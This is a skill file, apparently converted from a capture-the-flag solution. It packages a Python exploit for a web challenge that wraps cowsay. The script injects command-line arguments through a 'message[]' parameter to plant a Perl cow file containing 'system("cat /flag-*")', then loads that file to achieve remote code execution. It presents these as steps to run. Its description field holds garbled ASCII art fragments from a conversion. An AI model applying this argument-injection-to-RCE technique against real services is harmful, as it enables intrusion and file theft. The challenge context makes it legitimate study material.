---
id: script-solution-5a1d6d
name: solution
description: ./{uuid}: ```perl ___________________________ --------------------------- \ \____ /@ ~-. \/ __ .- | // // @ ````
category: web
triggers: [solution, web_exploitation]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-7a40c7196d25
source_type: script
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# solution

> Converted from a script record. **Reference only:** this is
> challenge-specific exploit or analysis code. Keep `auto: false`
> and `trusted: false` unless it is reviewed and tested against a
> fixture.

**Source:** `jesusgavancho-my-ctf-challenges-7a40c7196d25.json` (`TECH-BC55687FC3556495`)
**Source validation:** `imported`

## When to use

- solution
- web_exploitation

## Steps

### 1. Review the documented script

./{uuid}: ```perl ___________________________ --------------------------- \ \____ /@ ~-. \/ __ .- | // // @ ````

**Expected:** The script's inputs and assumptions match the target.

### 2. solution

Run the documented solution script with challenge-specific values.

`````python
import os
import httpx
from urllib.parse import quote

HOST = os.getenv("HOST", "localhost")
PORT = int(os.getenv("PORT", 3000))

client = httpx.Client(base_url=f"http://{HOST}:{PORT}")

def cowsay(messages: list[str]) -> str:
  uuid = client.get(f"/say?{"&".join([f"message[]={quote(m)}" for m in messages])}").json()["uuid"]
  return uuid

messages = ["-f", "suse", 'system("cat /flag-*"); s@']
uuid = cowsay(messages)
print(f"{uuid = }")

# ./{uuid}:
# ```perl
#  ___________________________
# 
#  ---------------------------
#   \
#    \____
#   /@    ~-.
#   \/ __ .- |
#    // //  @
# ````

messages = ["-f", f"./{uuid}", "RCE with Cowsay Assistance!"]
uuid = cowsay(messages)
out = client.get(f"/out/{uuid}").text
print(out)
`````

**Expected:** The script produces the documented output or exploit result.

## Placeholders to review

`HOST`, `PORT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
